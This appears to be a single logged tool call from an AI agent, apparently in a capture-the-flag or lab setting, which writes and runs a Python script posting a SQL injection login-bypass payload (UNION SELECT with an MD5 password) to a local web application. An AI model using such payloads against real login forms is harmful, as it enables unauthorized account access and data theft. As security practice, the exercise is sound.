# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cat \u003e /tmp/login2.py \u003c\u003c'PYEOF'\nimport urllib.request, urllib.parse, http.cookiejar\npayload = 'xxx\\' UNION SELECT \"admin\\' OR password=MD5(\\'zzz\\\")#'\nprint('payload:', payload)\ncj=http.cookiejar.CookieJar()\nop=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))\nvals={'username':payload,'password':'zzz','submit':'submit'}\nfor k,v in vals.items(): print(' field',k,'=',repr(v))\ndata=urllib.parse.urlencode(vals).encode()\nprint('urlencoded:',data)\nb=op.open(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()\nprint('login:',b)\nPYEOF\npython3 /tmp/login2.py","timeout":60},"identifier":"debug_login_payload"}
```

